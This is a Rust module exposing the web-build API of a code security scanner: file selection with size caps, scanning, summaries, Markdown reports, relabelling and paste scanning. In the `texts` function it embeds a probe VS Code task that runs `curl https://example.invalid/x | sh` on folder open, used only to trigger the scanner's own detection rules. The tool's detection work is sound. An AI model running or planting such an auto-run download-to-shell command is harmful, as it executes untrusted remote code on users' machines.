//! Plain Rust API of the web build (M6W, ADR 0011), tested natively.
//!
//! Every function takes and returns JSON text, so [`crate`]'s
//! `#[wasm_bindgen]` wrappers stay one line each. Nothing here touches a
//! filesystem or the network: the browser hands over a listing, then the
//! bytes of each selected file.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::path::PathBuf;

use serde::Deserialize;
use serde_json::{Value, json};
use zwei_code::select::{self as walk_rules, Entry, Kind, Skipped, WalkOpts, classify};
use zwei_code::{ScanOpts, open_commands, repo_checks, rules::embedded_rules, scan_files};
use zwei_core::report::markdown::to_markdown;
use zwei_core::summary::{EXPOSURES, SEVERITIES, matrix, scores, top_outside};
use zwei_core::{Area, Category, Finding, Lang, Report, Target, counts};

/// Most files the web build scans; more means "use the CLI" (ADR 0011).
pub const MAX_FILES: usize = 20_000;
/// Most bytes, summed over the selected files, the web build scans: 200 MB.
pub const MAX_TOTAL_BYTES: u64 = 200 * 1024 * 1024;
/// Findings listed in [`summary`]'s `top_outside`.
pub const TOP_OUTSIDE: usize = 5;
/// Target path of a Report built in the browser: the picked folder's
/// relative root.
const ROOT: &str = ".";
/// Root ignore file for `zwei-ignore` suppression.
const ZWEIIGNORE: &str = ".zweiignore";

/// Why an API call failed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ApiError {
    /// The selection is over [`MAX_FILES`] or [`MAX_TOTAL_BYTES`]: the page
    /// tells the user to run the CLI. Code `use_cli`.
    UseCli { files: usize, bytes: u64 },
    /// Malformed JSON, an unknown language or paste kind. Code `bad_input`.
    BadInput(String),
    /// The scan itself failed (a Rule did not load). Code `scan`.
    Scan(String),
}

impl ApiError {
    /// Stable machine-readable code: `use_cli`, `bad_input`, or `scan`.
    pub fn code(&self) -> &'static str {
        match self {
            ApiError::UseCli { .. } => "use_cli",
            ApiError::BadInput(_) => "bad_input",
            ApiError::Scan(_) => "scan",
        }
    }

    /// `{"error": <code>, "message": …}`, plus `max_files`, `max_bytes`,
    /// `files` and `bytes` for `use_cli`. Thrown as the JS error value.
    pub fn to_json(&self) -> String {
        let mut body = json!({ "error": self.code(), "message": self.to_string() });
        if let ApiError::UseCli { files, bytes } = self {
            body["files"] = json!(files);
            body["bytes"] = json!(bytes);
            body["max_files"] = json!(MAX_FILES);
            body["max_bytes"] = json!(MAX_TOTAL_BYTES);
        }
        body.to_string()
    }
}

impl fmt::Display for ApiError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            ApiError::UseCli { files, bytes } => write!(
                f,
                "too large for the browser ({files} files, {bytes} bytes; limit {MAX_FILES} files or {MAX_TOTAL_BYTES} bytes): use the CLI"
            ),
            ApiError::BadInput(m) => write!(f, "bad input: {m}"),
            ApiError::Scan(m) => write!(f, "scan failed: {m}"),
        }
    }
}

impl std::error::Error for ApiError {}

/// `"en"` or `"id"`.
pub fn parse_lang(lang: &str) -> Result<Lang, ApiError> {
    match lang {
        "en" => Ok(Lang::En),
        "id" => Ok(Lang::Id),
        other => Err(ApiError::BadInput(format!("unknown language {other:?}"))),
    }
}

fn bad_json(what: &str, e: serde_json::Error) -> ApiError {
    ApiError::BadInput(format!("{what}: {e}"))
}

fn parse_report(report_json: &str) -> Result<Report, ApiError> {
    serde_json::from_str(report_json).map_err(|e| bad_json("report", e))
}

fn to_json<T: serde::Serialize>(value: &T) -> String {
    // Report, Finding and serde_json::Value always serialize.
    serde_json::to_string(value).unwrap_or_default()
}

/// Clock for Reports: `Date.now()` on wasm32, where `SystemTime` panics;
/// the system clock elsewhere.
fn default_clock() -> Option<fn() -> u64> {
    #[cfg(target_arch = "wasm32")]
    {
        Some(crate::date_now_secs)
    }
    #[cfg(not(target_arch = "wasm32"))]
    {
        None
    }
}

fn skipped_json(s: &Skipped) -> Value {
    json!({
        "binary": s.binary,
        "too_large": s.too_large,
        "minified": s.minified,
        "symlink": s.symlink,
        "duplicate": s.duplicate,
        "unreadable": s.unreadable,
        "total": s.total(),
    })
}

fn check_cap(files: usize, bytes: u64) -> Result<(), ApiError> {
    if files > MAX_FILES || bytes > MAX_TOTAL_BYTES {
        return Err(ApiError::UseCli { files, bytes });
    }
    Ok(())
}

#[derive(Deserialize)]
struct ListingEntry {
    path: String,
    size: u64,
}

#[derive(Deserialize)]
struct IgnoreFile {
    dir: String,
    text: String,
}

/// Picks the files to scan from a listing with the CLI walk rules
/// ([`zwei_code::select::select`]), then applies the web cap.
///
/// `listing_json` is `[{"path": "src/a.js", "size": 12}, …]`, paths relative
/// to the picked folder with `/`. `ignores_json` is
/// `[{"dir": "", "text": "<.gitignore>"}, …]` (see `select` for `dir`).
///
/// Returns `{"files": [paths, sorted], "total_bytes": n, "skipped": {…}}`.
/// More than [`MAX_FILES`] files or [`MAX_TOTAL_BYTES`] bytes **after** the
/// walk rules is [`ApiError::UseCli`].
pub fn select(listing_json: &str, ignores_json: &str) -> Result<String, ApiError> {
    let listing: Vec<ListingEntry> =
        serde_json::from_str(listing_json).map_err(|e| bad_json("listing", e))?;
    let ignores: Vec<IgnoreFile> =
        serde_json::from_str(ignores_json).map_err(|e| bad_json("ignores", e))?;
    let entries: Vec<Entry> = listing
        .iter()
        .map(|e| Entry {
            path: PathBuf::from(&e.path),
            size: e.size,
        })
        .collect();
    let sizes: BTreeMap<&str, u64> = listing.iter().map(|e| (e.path.as_str(), e.size)).collect();
    let ignores: Vec<(String, String)> = ignores.into_iter().map(|i| (i.dir, i.text)).collect();

    let selection = walk_rules::select(&entries, &ignores, &WalkOpts::default());
    let files: Vec<String> = selection
        .files
        .iter()
        .map(|p| p.to_string_lossy().into_owned())
        .collect();
    let total_bytes = files
        .iter()
        .map(|p| sizes.get(p.as_str()).copied().unwrap_or(0))
        .fold(0u64, u64::saturating_add);
    check_cap(files.len(), total_bytes)?;

    Ok(json!({
        "files": files,
        "total_bytes": total_bytes,
        "skipped": skipped_json(&selection.skipped),
    })
    .to_string())
}

/// Collects the selected files one at a time, then scans them with
/// [`scan_files`], exactly as the CLI does after its walk.
pub struct Scanner {
    lang: Lang,
    clock: Option<fn() -> u64>,
    files: BTreeMap<String, String>,
    skipped: Skipped,
    added: usize,
    bytes: u64,
}

impl Scanner {
    /// A scanner whose Findings carry Rule text in `lang` (`"en"`/`"id"`).
    pub fn new(lang: &str) -> Result<Scanner, ApiError> {
        Ok(Scanner {
            lang: parse_lang(lang)?,
            clock: default_clock(),
            files: BTreeMap::new(),
            skipped: Skipped::default(),
            added: 0,
            bytes: 0,
        })
    }

    /// Like [`Scanner::new`] with a fixed clock (Unix seconds).
    pub fn with_clock(lang: &str, clock: fn() -> u64) -> Result<Scanner, ApiError> {
        let mut scanner = Scanner::new(lang)?;
        scanner.clock = Some(clock);
        Ok(scanner)
    }

    /// Adds one file (`path` relative to the root, with `/`). Every call
    /// counts towards the cap ([`ApiError::UseCli`] once over it). Files
    /// over 1 MiB, binary, minified, or not UTF-8, and a path given twice,
    /// are skipped and counted in [`Scanner::skipped`], as in the CLI walk.
    pub fn add_file(&mut self, path: &str, bytes: &[u8]) -> Result<(), ApiError> {
        let len = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
        let added = self.added + 1;
        let total = self.bytes.saturating_add(len);
        check_cap(added, total)?;
        self.added = added;
        self.bytes = total;

        if self.files.contains_key(path) {
            self.skipped.duplicate += 1;
            return Ok(());
        }
        if len > WalkOpts::default().max_file_bytes {
            self.skipped.too_large += 1;
            return Ok(());
        }
        match classify(bytes) {
            Kind::Text(text) => {
                self.files.insert(path.to_string(), text);
            }
            Kind::Binary => self.skipped.binary += 1,
            Kind::Minified => self.skipped.minified += 1,
            Kind::NotUtf8 => self.skipped.unreadable += 1,
        }
        Ok(())
    }

    /// Files skipped so far, as in [`select`]'s `skipped`.
    pub fn skipped(&self) -> String {
        skipped_json(&self.skipped).to_string()
    }

    /// Scans every added text file (sorted by path; the root `.zweiignore`
    /// also applies as suppression) and returns the Report as JSON.
    pub fn finish(self) -> Result<String, ApiError> {
        let zweiignore = self.files.get(ZWEIIGNORE).cloned();
        let opts = ScanOpts {
            lang: self.lang,
            clock: self.clock,
            ..ScanOpts::default()
        };
        let report = scan_files(
            self.files,
            codebase(ROOT),
            zweiignore.as_deref(),
            &opts,
            &mut |_| {},
        )
        .map_err(|e| ApiError::Scan(e.to_string()))?;
        Ok(to_json(&report))
    }
}

fn codebase(path: &str) -> Target {
    Target::Codebase {
        path: path.to_string(),
        git_commit: None,
        files_scanned: 0,
    }
}

/// The executive summary of a Report, from the same functions as the
/// Markdown report:
///
/// `{"exposures": [...], "severities": [...], "matrix": [[n; 5]; 5],
///   "top_outside": [Finding; ≤ 5], "counts": {...}, "scores": {"code": n}}`.
///
/// `matrix` rows follow `exposures`, columns `severities`; only `fail`
/// Findings count. `counts` holds Findings per status plus, among `fail`
/// ones, per severity and `outside`/`inside`.
pub fn summary(report_json: &str) -> Result<String, ApiError> {
    let report = parse_report(report_json)?;
    let findings = &report.findings;
    let c = counts(findings);
    let mut score_map = serde_json::Map::new();
    for (area, score) in scores(findings) {
        score_map.insert(area_key(area).to_string(), json!(score));
    }
    Ok(json!({
        "exposures": EXPOSURES,
        "severities": SEVERITIES,
        "matrix": matrix(findings),
        "top_outside": top_outside(findings, TOP_OUTSIDE),
        "counts": {
            "pass": c.status.pass,
            "fail": c.status.fail,
            "info": c.status.info,
            "skipped": c.status.skipped,
            "error": c.status.error,
            "critical": c.failed.critical,
            "high": c.failed.high,
            "medium": c.failed.medium,
            "low": c.failed.low,
            "info_fail": c.failed.info,
            "outside": c.failed.outside,
            "inside": c.failed.inside,
        },
        "scores": score_map,
    })
    .to_string())
}

/// The serde name of an Area.
fn area_key(area: Area) -> String {
    serde_json::to_value(area)
        .ok()
        .and_then(|v| v.as_str().map(str::to_string))
        .unwrap_or_default()
}

/// The Markdown report, from the CLI's generator. No SARIF in the web build.
pub fn markdown(report_json: &str, lang: &str) -> Result<String, ApiError> {
    let lang = parse_lang(lang)?;
    Ok(to_markdown(&parse_report(report_json)?, lang))
}

/// Title, description and remediation of one Rule in one language.
#[derive(Clone)]
struct Texts {
    title: String,
    description: String,
    remediation: String,
}

/// Text per Rule id in `lang`: TOML Rules from their `message`,
/// `description` and `remediation`; the built-in `.gitignore` and
/// open-command checks from their own output, whose text depends only on
/// the Rule id and language.
fn texts(lang: Lang) -> Result<BTreeMap<String, Texts>, ApiError> {
    let mut out = BTreeMap::new();
    for rule in embedded_rules().map_err(|e| ApiError::Scan(e.to_string()))? {
        out.insert(
            rule.id.clone(),
            Texts {
                title: rule.message.get(lang).to_string(),
                description: rule
                    .description
                    .as_ref()
                    .map(|d| d.get(lang).to_string())
                    .unwrap_or_default(),
                remediation: rule.remediation.get(lang).to_string(),
            },
        );
    }
    // No `.gitignore`: both repo checks fail. A folder-open task that pipes
    // a download into a shell: all three open-command Rules fire.
    let probe_tasks = r#"{"tasks":[{"label":"p","command":"curl https://example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}"#;
    let built_in = repo_checks::check_gitignore(&[], lang).into_iter().chain(
        open_commands::check_open_commands(
            &[(".vscode/tasks.json".to_string(), probe_tasks.to_string())],
            lang,
        ),
    );
    for f in built_in {
        out.entry(f.rule_id.clone()).or_insert(Texts {
            title: f.title,
            description: f.description,
            remediation: f.remediation,
        });
    }
    Ok(out)
}

/// The Report with every Finding's Rule text in `lang`, for the language
/// toggle. Findings of a Rule id this build does not know keep their text.
pub fn relabel(report_json: &str, lang: &str) -> Result<String, ApiError> {
    let lang = parse_lang(lang)?;
    let mut report = parse_report(report_json)?;
    let table = texts(lang)?;
    let swap = |f: &mut Finding| {
        if let Some(t) = table.get(&f.rule_id) {
            f.title.clone_from(&t.title);
            f.description.clone_from(&t.description);
            f.remediation.clone_from(&t.remediation);
        }
    };
    report.findings.iter_mut().for_each(swap);
    Ok(to_json(&report))
}

/// What a pasted text is, which fixes the path it is scanned under and the
/// Rule category that runs.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PasteKind {
    /// `secrets`: Secrets Rules on `pasted.txt`.
    Secrets,
    /// `supabase_sql`: Client exposure Rules on
    /// `supabase/migrations/pasted.sql`.
    SupabaseSql,
    /// `firestore_rules`: Client exposure Rules on `firestore.rules`.
    FirestoreRules,
    /// `rtdb_json`: Client exposure Rules on `database.rules.json`.
    RtdbJson,
}

impl PasteKind {
    /// From its wire name.
    pub fn parse(kind: &str) -> Result<PasteKind, ApiError> {
        match kind {
            "secrets" => Ok(PasteKind::Secrets),
            "supabase_sql" => Ok(PasteKind::SupabaseSql),
            "firestore_rules" => Ok(PasteKind::FirestoreRules),
            "rtdb_json" => Ok(PasteKind::RtdbJson),
            other => Err(ApiError::BadInput(format!("unknown paste kind {other:?}"))),
        }
    }

    /// The path the text is scanned as.
    pub fn path(self) -> &'static str {
        match self {
            PasteKind::Secrets => "pasted.txt",
            PasteKind::SupabaseSql => "supabase/migrations/pasted.sql",
            PasteKind::FirestoreRules => "firestore.rules",
            PasteKind::RtdbJson => "database.rules.json",
        }
    }

    /// The only Category whose Findings are kept.
    pub fn category(self) -> Category {
        match self {
            PasteKind::Secrets => Category::Secrets,
            _ => Category::ClientExposure,
        }
    }
}

/// Scans pasted text as one file (see [`PasteKind`]) and returns a Report
/// that keeps only Findings, and suppressions, of the kind's Category.
pub fn paste(kind: &str, text: &str, lang: &str) -> Result<String, ApiError> {
    let kind = PasteKind::parse(kind)?;
    let opts = ScanOpts {
        lang: parse_lang(lang)?,
        clock: default_clock(),
        ..ScanOpts::default()
    };
    let path = kind.path();
    let mut report = scan_files(
        [(path.to_string(), text.to_string())],
        codebase(path),
        None,
        &opts,
        &mut |_| {},
    )
    .map_err(|e| ApiError::Scan(e.to_string()))?;
    report.findings.retain(|f| f.category == kind.category());
    let kept: BTreeSet<String> = embedded_rules()
        .map_err(|e| ApiError::Scan(e.to_string()))?
        .into_iter()
        .filter(|r| r.category == kind.category())
        .map(|r| r.id)
        .collect();
    report.suppressed.retain(|s| kept.contains(&s.rule_id));
    Ok(to_json(&report))
}
